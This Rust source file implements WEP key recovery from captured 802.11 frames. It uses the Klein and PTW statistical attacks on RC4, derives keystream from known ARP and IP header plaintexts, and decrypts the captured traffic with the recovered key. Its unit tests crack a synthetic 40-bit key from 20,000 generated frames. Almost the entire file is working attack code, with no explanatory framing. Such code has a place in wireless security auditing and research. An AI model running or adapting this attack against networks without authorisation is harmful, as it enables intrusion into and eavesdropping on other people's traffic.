const N:usize=256;
const KEYHSBYTES:usize=29;
const KSBYTES:usize=32;
const TESTBYTES:usize=6;

#[derive(Clone,Copy,Default)]
struct TableEntry{votes:i32,b:u8}

#[derive(Clone)]
struct PtwSession{iv:[u8;3],keystream:[u8;KSBYTES],weight:i32}

struct PtwControl{iv:[u8;3],chunks:Vec<([u8;KSBYTES],i32)>}

struct PtwState{
    seen:std::collections::HashSet<[u8;3]>,
    sessions:Vec<PtwSession>,
    control:Vec<PtwControl>,
    table:[[TableEntry;N];KEYHSBYTES],
}
impl PtwState{
    fn new()->Self{
        let mut state=Self{seen:Default::default(),sessions:Vec::new(),control:Vec::new(),table:[[TableEntry::default();N];KEYHSBYTES]};
        for i in 0..KEYHSBYTES{for j in 0..N{state.table[i][j].b=j as u8}}
        state
    }
    fn add(&mut self,iv:[u8;3],chunks:&[([u8;KSBYTES],i32)]){
        if self.seen.contains(&iv){return}
        self.seen.insert(iv);
        for (keystream,weight) in chunks{
            let mut sums=[0u8;KEYHSBYTES];
            guess_key_bytes(3,&iv,keystream,&mut sums,KEYHSBYTES);
            for (i,&sum) in sums.iter().enumerate(){self.table[i][sum as usize].votes+=*weight}
            self.sessions.push(PtwSession{iv,keystream:*keystream,weight:*weight});
        }
        if self.control.len()<10_000{self.control.push(PtwControl{iv,chunks:chunks.to_vec()})}
    }
    fn correct(&self,key:&[u8])->bool{
        if self.control.len()<3{return false}
        let count=self.control.len().min(10);
        for i in 0..count{
            let idx=(i*self.control.len())/count;
            let s=&self.control[idx];
            if !s.chunks.iter().any(|(ks,_)|rc4_test(&s.iv,key,&ks[..TESTBYTES])){return false}
        }
        true
    }
}

fn rc4_crypt(seed:&[u8],data:&[u8])->Vec<u8>{
    let mut state=[0u8;N];
    for (i,x) in state.iter_mut().enumerate(){*x=i as u8}
    let mut j=0u8;
    for i in 0..N{
        j=j.wrapping_add(state[i]).wrapping_add(seed[i%seed.len()]);
        state.swap(i,j as usize);
    }
    let mut out=data.to_vec();let (mut i,mut j)=(0u8,0u8);
    for b in &mut out{
        i=i.wrapping_add(1);j=j.wrapping_add(state[i as usize]);state.swap(i as usize,j as usize);
        *b^=state[state[i as usize].wrapping_add(state[j as usize])as usize];
    }
    out
}

fn rc4_test(iv:&[u8;3],key:&[u8],keystream:&[u8])->bool{
    let mut seed=Vec::with_capacity(3+key.len());seed.extend_from_slice(iv);seed.extend_from_slice(key);
    rc4_crypt(&seed,&[0;TESTBYTES]).as_slice()==keystream
}

fn guess_key_bytes(ivlen:usize,iv:&[u8],keystream:&[u8;KSBYTES],result:&mut [u8;KEYHSBYTES],kb:usize){
    let mut state=[0u8;N];
    for (i,x) in state.iter_mut().enumerate(){*x=i as u8}
    let mut j=0u8;
    for i in 0..ivlen{
        j=j.wrapping_add(state[i]).wrapping_add(iv[i]);
        state.swap(i,j as usize);
    }
    let mut jj=ivlen;
    let mut s=0u8;
    for out in result.iter_mut().take(kb.min(KEYHSBYTES)){
        let tmp=(jj as u8).wrapping_sub(keystream[jj-1]);
        let ii=state.iter().position(|x|*x==tmp).unwrap_or(0) as u8;
        s=s.wrapping_add(state[jj]);
        *out=ii.wrapping_sub(j.wrapping_add(s));
        jj+=1;
    }
}

fn compare_entries(a:&TableEntry,b:&TableEntry)->std::cmp::Ordering{b.votes.cmp(&a.votes).then(a.b.cmp(&b.b))}

#[derive(Clone,Copy)]
struct SortHelper{keybyte:usize,value:u8,distance:i32}
#[derive(Clone,Copy)]
struct DoubleSortHelper{keybyte:usize,difference:f64}

fn getdrv(table:&[[TableEntry;N]],keylen:usize,normal:&mut [f64],ausreisser:&mut [f64]){
    const EVAL:[f64;13]=[0.00534392069257663,0.00531787585068872,0.00531345769225911,0.00528812219217898,0.00525997750378221,0.00522647312237696,0.00519132541143668,0.0051477139367225,0.00510438884847959,0.00505484662057323,0.00500502783556246,0.00495094196451801,0.0048983441590402];
    let numvotes:i32=table[0].iter().map(|x|x.votes).sum();
    let e=numvotes as f64/N as f64;
    for i in 0..keylen.min(EVAL.len()){
        let emax=EVAL[i]*numvotes as f64;
        let e2=(1.0-EVAL[i])/255.0*numvotes as f64;
        normal[i]=0.0;ausreisser[i]=0.0;
        let maxpos=table[i].iter().enumerate().max_by_key(|(_,x)|x.votes).map(|(j,_)|j).unwrap_or(0);
        for j in 0..N{
            let mut help=if j==maxpos{1.0-table[i][j].votes as f64/emax}else{1.0-table[i][j].votes as f64/e2};
            ausreisser[i]+=help*help;
            help=1.0-table[i][j].votes as f64/e;
            normal[i]+=help*help;
        }
    }
}

fn do_round(
    sorted:&[[TableEntry;N]],
    keybyte:usize,
    fixat:Option<usize>,
    fixvalue:u8,
    choices:&[usize],
    key:&mut [u8],
    state:&PtwState,
    sum:u8,
    strong:&[bool],
)->bool{
    if keybyte==key.len(){return state.correct(key)}
    if keybyte==fixat.unwrap_or(usize::MAX){
        key[keybyte]=fixvalue.wrapping_sub(sum);
        return do_round(sorted,keybyte+1,fixat,fixvalue,choices,key,state,fixvalue,strong);
    }
    if strong[keybyte]{
        let mut tmp=(3+keybyte)as u8;
        for i in (1..keybyte).rev(){
            tmp=tmp.wrapping_add(3).wrapping_add(key[i]).wrapping_add(i as u8);
            key[keybyte]=0u8.wrapping_sub(tmp);
            if do_round(sorted,keybyte+1,fixat,fixvalue,choices,key,state,0u8.wrapping_sub(tmp).wrapping_add(sum),strong){return true}
        }
        return false;
    }
    for ent in sorted[keybyte].iter().take(choices[keybyte].min(N)){
        key[keybyte]=ent.b.wrapping_sub(sum);
        if do_round(sorted,keybyte+1,fixat,fixvalue,choices,key,state,ent.b,strong){return true}
    }
    false
}

fn do_computation(state:&PtwState,key:&mut [u8],keylen:usize,table:&[[TableEntry;N]],sh:&[SortHelper],strong:&[bool],keylimit:usize)->bool{
    let mut choices=vec![1usize;keylen];
    for (i,s) in strong.iter().take(keylen).enumerate(){if *s{choices[i]=i.max(1)}}
    let mut i=0usize;let mut prod=0usize;let mut fixat=None;let mut fixvalue=0u8;
    while prod<keylimit{
        if do_round(table,0,fixat,fixvalue,&choices,key,state,0,strong){return true}
        while i<sh.len()&&strong[sh[i].keybyte]{i+=1}
        if i>=sh.len(){break}
        choices[sh[i].keybyte]+=1;
        fixat=Some(sh[i].keybyte);fixvalue=sh[i].value;
        prod=choices.iter().product();
        i+=1;
    }
    false
}

fn compute_ptw(state:&PtwState,keylen:usize,keylimit:usize)->Option<Vec<u8>>{
    if keylen==0||keylen>KEYHSBYTES||keylen+3>KSBYTES{return None}
    let mut table=state.table[..keylen].to_vec();
    // Klein attack first: useful with a large number of known-keystream sessions.
    let mut fullkey=vec![0u8;3+keylen];
    let mut klein_table=vec![vec![TableEntry::default();N];keylen];
    for i in 0..keylen{for j in 0..N{klein_table[i][j].b=j as u8}}
    for i in 0..keylen{
        for row in &mut klein_table[i]{row.votes=0}
        for s in &state.sessions{
            fullkey[..3].copy_from_slice(&s.iv);
            let mut tmp=[0u8;KEYHSBYTES];
            guess_key_bytes(i+3,&fullkey[..i+3],&s.keystream,&mut tmp,1);
            klein_table[i][tmp[0]as usize].votes+=s.weight;
        }
        klein_table[i].sort_by(compare_entries);
        fullkey[i+3]=klein_table[i][0].b;
    }
    if state.correct(&fullkey[3..]){return Some(fullkey[3..].to_vec())}

    for i in 0..keylen{table[i]=state.table[i];table[i].sort_by(compare_entries)}
    let mut sh=Vec::with_capacity(keylen*(N-1));
    for i in 0..keylen{
        for j in 1..N{
            sh.push(SortHelper{keybyte:i,value:table[i][j].b,distance:table[i][0].votes-table[i][j].votes});
        }
    }
    sh.sort_by(|a,b|a.distance.cmp(&b.distance).then_with(||a.keybyte.cmp(&b.keybyte)).then_with(||a.value.cmp(&b.value)));
    let mut key=vec![0u8;keylen];
    let mut strong=vec![false;keylen];
    let onestrong=(keylimit/10)*2;
    let twostrong=keylimit/10;
    let simple=keylimit.saturating_sub(onestrong+twostrong);
    if do_computation(state,&mut key,keylen,&table,&sh,&strong,simple.max(1)){return Some(key)}

    let mut normal=vec![0.0;keylen];let mut aus=vec![0.0;keylen];
    getdrv(&state.table,keylen,&mut normal,&mut aus);
    let mut helper=Vec::new();
    for i in 0..keylen.saturating_sub(1){helper.push(DoubleSortHelper{keybyte:i+1,difference:normal[i+1]-aus[i+1]})}
    helper.sort_by(|a,b|a.difference.partial_cmp(&b.difference).unwrap_or(std::cmp::Ordering::Equal).then_with(||a.keybyte.cmp(&b.keybyte)));
    if let Some(first)=helper.first(){strong[first.keybyte]=true}
    if do_computation(state,&mut key,keylen,&table,&sh,&strong,onestrong.max(1)){return Some(key)}
    if let Some(second)=helper.get(1){strong[second.keybyte]=true}
    if do_computation(state,&mut key,keylen,&table,&sh,&strong,twostrong.max(1)){return Some(key)}
    None
}

fn fc_addrs(frame:&[u8])->Option<(u16,usize,usize,[u8;6],[u8;6])>{
    if frame.len()<24{return None}
    let fc=u16::from_le_bytes([frame[0],frame[1]]);
    let typ=(fc>>2)&3;
    if typ!=2{return None}
    let tods=fc&0x0100!=0;let fromds=fc&0x0200!=0;
    let hdrlen=if tods&&fromds{30}else{24};
    let subtype=(fc>>4)&15;
    let qos=if subtype&0x8!=0{2}else{0};
    if frame.len()<hdrlen+qos{return None}
    let (da,sa,_bssid):([u8;6],[u8;6],[u8;6])=if tods&&fromds{
        (frame[16..22].try_into().ok()?,frame[24..30].try_into().ok()?,frame[4..10].try_into().ok()?)
    }else if tods{
        (frame[16..22].try_into().ok()?,frame[10..16].try_into().ok()?,frame[4..10].try_into().ok()?)
    }else if fromds{
        (frame[4..10].try_into().ok()?,frame[16..22].try_into().ok()?,frame[10..16].try_into().ok()?)
    }else{
        (frame[4..10].try_into().ok()?,frame[10..16].try_into().ok()?,frame[16..22].try_into().ok()?)
    };
    Some((fc,hdrlen,hdrlen+qos,da,sa))
}

fn known_plaintexts(frame:&[u8],data_len:usize)->Vec<(Vec<u8>,i32)>{
    const SNAP:&[u8]=b"\xaa\xaa\x03\x00\x00\x00";
    let Some((_,_,_,da,sa))=fc_addrs(frame)else{return Vec::new()};
    let broadcast=[0xffu8;6];
    if data_len==36||data_len==54{
        let mut clear=Vec::with_capacity(24);
        clear.extend_from_slice(SNAP);clear.extend_from_slice(b"\x08\x06");
        clear.extend_from_slice(b"\x00\x01\x08\x00\x06\x04");
        clear.extend_from_slice(if da==broadcast{b"\x00\x01"}else{b"\x00\x02"});
        clear.extend_from_slice(&sa);
        return vec![(clear,256)];
    }
    if data_len==58{
        let mut clear=Vec::with_capacity(18);
        clear.extend_from_slice(b"\xaa\xaa\x03\x00\x40\x96\x00\x00");
        clear.extend_from_slice(b"\x00\x32\x40\x01");clear.extend_from_slice(&da);
        return vec![(clear,256)];
    }
    if da==[0x01,0x80,0xc2,0,0,0]{
        return vec![(b"\x42\x42\x03\x00\x00\x00\x00\x00".to_vec(),256)];
    }
    if da==[0x01,0x00,0x0c,0xcc,0xcc,0xcc]{
        return vec![(b"\xaa\xaa\x03\x00\x00\x0c\x20".to_vec(),256)];
    }
    let iplen=(data_len-8).min(0xffff) as u16;
    let mut base=Vec::with_capacity(18);
    base.extend_from_slice(SNAP);base.extend_from_slice(b"\x08\x00");base.extend_from_slice(b"\x45\x00");base.extend_from_slice(&iplen.to_be_bytes());base.extend_from_slice(b"\x00\x00");base.extend_from_slice(b"\x40\x00");
    let mut nofrag=base.clone();nofrag[14]=0;nofrag[15]=0;
    vec![(base,220),(nofrag,36)]
}

#[derive(Clone)]
pub struct WepSession{
    pub bssid:[u8;6],
    pub keyid:u8,
    pub iv:[u8;3],
    pub chunks:Vec<([u8;KSBYTES],i32)>,
}

pub fn wep_frame_info(frame:&[u8])->Option<([u8;6],u8,[u8;3],usize)>{
    let frame=crate::strip_fcs(frame);
    let (fc,_hdr,body,da,_sa)=fc_addrs(frame)?;
    if fc&0x4000==0||frame.len()<body+8{return None}
    if frame[body+3]&0x20!=0{return None}
    let data_len=frame.len()-body-8;
    let bssid=if fc&0x0100!=0&&fc&0x0200==0{frame[4..10].try_into().ok()?}else if fc&0x0200!=0{frame[10..16].try_into().ok()?}else{frame[16..22].try_into().ok()?};
    let _=da;
    Some((bssid,frame[body+3]>>6,frame[body..body+3].try_into().ok()?,data_len))
}

pub fn wep_session(frame:&[u8])->Option<WepSession>{
    let frame=crate::strip_fcs(frame);
    let (fc,_hdr,body,_da,_sa)=fc_addrs(frame)?;
    if fc&0x4000==0||frame.len()<body+8{return None}
    if frame[body+3]&0x20!=0{return None}
    let data_len=frame.len()-body-8;
    if data_len<8{return None}
    let known=known_plaintexts(frame,data_len);
    if known.is_empty(){return None}
    let encrypted=&frame[body+4..body+4+data_len];
    let mut chunks=Vec::new();
    for (clear,weight) in known{
        if clear.len()<8||clear.len()>KSBYTES{continue}
        let mut ks=[0u8;KSBYTES];
        for (i,b) in clear.iter().enumerate(){ks[i]=b^encrypted.get(i).copied().unwrap_or(0)}
        chunks.push((ks,weight));
    }
    if chunks.is_empty(){return None}
    let bssid=if fc&0x0100!=0&&fc&0x0200==0{frame[4..10].try_into().ok()?}else if fc&0x0200!=0{frame[10..16].try_into().ok()?}else{frame[16..22].try_into().ok()?};
    Some(WepSession{bssid,keyid:frame[body+3]>>6,iv:frame[body..body+3].try_into().ok()?,chunks})
}

pub fn wep_decrypt(frame:&[u8],key:&[u8])->Option<(Vec<u8>,Option<u16>)>{
    let frame=crate::strip_fcs(frame);
    let (fc,_hdr,body,_da,_sa)=fc_addrs(frame)?;
    if fc&0x4000==0||frame.len()<body+8{return None}
    if frame[body+3]&0x20!=0{return None}
    let mut seed=Vec::with_capacity(3+key.len());seed.extend_from_slice(&frame[body..body+3]);seed.extend_from_slice(key);
    let decoded=rc4_crypt(&seed,&frame[body+4..]);
    if decoded.len()<5{return None}
    let data=&decoded[..decoded.len()-4];
    let icv=u32::from_le_bytes(decoded[decoded.len()-4..].try_into().ok()?);
    if crate::crc32_ieee(data)!=icv{return None}
    let etype=if data.len()>=8&&data[0]==0xaa&&data[1]==0xaa{Some(u16::from_be_bytes([data[6],data[7]]))}else{None};
    Some((data.to_vec(),etype))
}

pub fn wep_ethernet_frame(frame:&[u8],plaintext:&[u8])->Option<Vec<u8>>{
    let frame=crate::strip_fcs(frame);
    let (_,_,_,da,sa)=fc_addrs(frame)?;
    if plaintext.len()>u16::MAX as usize+8{return None}
    let mut out=Vec::with_capacity(plaintext.len()+6);
    out.extend_from_slice(&da);out.extend_from_slice(&sa);
    if plaintext.len()>=8&&plaintext[0]==0xaa&&plaintext[1]==0xaa&&plaintext[2]==0x03{
        out.extend_from_slice(&plaintext[6..8]);
        out.extend_from_slice(&plaintext[8..]);
    }else{
        out.extend_from_slice(&(plaintext.len() as u16).to_be_bytes());
        out.extend_from_slice(plaintext);
    }
    Some(out)
}

#[derive(Clone)]
pub struct WepRecovery{
    pub key:Vec<u8>,
    pub keyid:u8,
    pub bssid:[u8;6],
    pub iv_count:usize,
    pub decrypted:usize,
}

pub fn wep_recover_key<T:AsRef<[u8]>>(frames:&[T])->Option<WepRecovery>{
    let mut groups=std::collections::BTreeMap::<(Vec<u8>,u8),(PtwState,Vec<Vec<u8>>)>::new();
    for frame in frames.iter().take(600_000){
        let Some(s)=wep_session(frame.as_ref()) else{continue};
        let e=groups.entry((s.bssid.to_vec(),s.keyid)).or_insert_with(||(PtwState::new(),Vec::new()));
        e.0.add(s.iv,&s.chunks);
        if e.1.len()<30_000{e.1.push(frame.as_ref().to_vec())}
    }
    let mut groups:Vec<_>=groups.into_iter().collect();
    groups.sort_by_key(|(_,(state,_))|std::cmp::Reverse(state.seen.len()));
    for ((bssid,keyid),(state,frames)) in groups{
        if state.seen.len()<20{continue}
        for (keylen,limit) in [(5usize,1_000usize),(13,60_000),(5,60_000)]{
            let Some(key)=compute_ptw(&state,keylen,limit) else{continue};
            let mut decrypted=0usize;
            for frame in &frames{if wep_decrypt(frame,&key).is_some(){decrypted+=1}if decrypted>=5{break}}
            if decrypted>0{
                return Some(WepRecovery{key,keyid,bssid:bssid.try_into().unwrap_or([0;6]),iv_count:state.seen.len(),decrypted});
            }
        }
    }
    None
}

#[cfg(test)]
mod tests{
    use super::*;

    fn enc_frame(iv:[u8;3],key:&[u8],plain:&[u8],idx:u32)->Vec<u8>{
        let fc:u16=0x4108;
        let mut f=Vec::new();
        f.extend_from_slice(&fc.to_le_bytes());f.extend_from_slice(&0u16.to_le_bytes());
        f.extend_from_slice(&[0x00,0x12,0xbf,0x12,0x32,0x29]); // addr1/bssid
        f.extend_from_slice(&[0x02,0x00,0x00,0x00,0x00,(idx%251)as u8+1]); // addr2/source
        f.extend_from_slice(&[0xff;6]); // addr3/destination
        f.extend_from_slice(&0u16.to_le_bytes());
        f.extend_from_slice(&iv);f.push(0);
        let icv=crate::crc32_ieee(plain).to_le_bytes();
        let mut body=plain.to_vec();body.extend_from_slice(&icv);
        let mut seed=iv.to_vec();seed.extend_from_slice(key);
        f.extend_from_slice(&rc4_crypt(&seed,&body));
        f
    }
    fn arp_plain()->Vec<u8>{
        let mut p=b"\xaa\xaa\x03\x00\x00\x00\x08\x06\x00\x01\x08\x00\x06\x04\x00\x01".to_vec();
        p.extend_from_slice(&[0x02,0,0,0,0,1]);p.resize(54,0);p
    }
    #[test]
    fn wep_roundtrip_validates_icv(){
        let key=b"wep01";let plain=arp_plain();let frame=enc_frame([1,2,3],key,&plain,1);
        let (dec,etype)=wep_decrypt(&frame,key).unwrap();
        assert_eq!(dec,plain);assert_eq!(etype,Some(0x0806));
        assert!(wep_decrypt(&frame,b"wep02").is_none());
    }
    #[test]
    fn ptw_recovers_synthetic_wep40(){
        let key=[0x11,0x22,0x33,0x44,0x55];let plain=arp_plain();
        let mut frames=Vec::new();let mut x=0x12345678u32;
        for i in 0..20_000u32{
            x=x.wrapping_mul(1664525).wrapping_add(1013904223);
            let iv=[(x>>16)as u8,(x>>8)as u8,x as u8];
            frames.push(enc_frame(iv,&key,&plain,i));
        }
        let rec=wep_recover_key(&frames).expect("ptw recovery");
        assert_eq!(rec.key,key);
        assert!(rec.decrypted>0);
    }
}
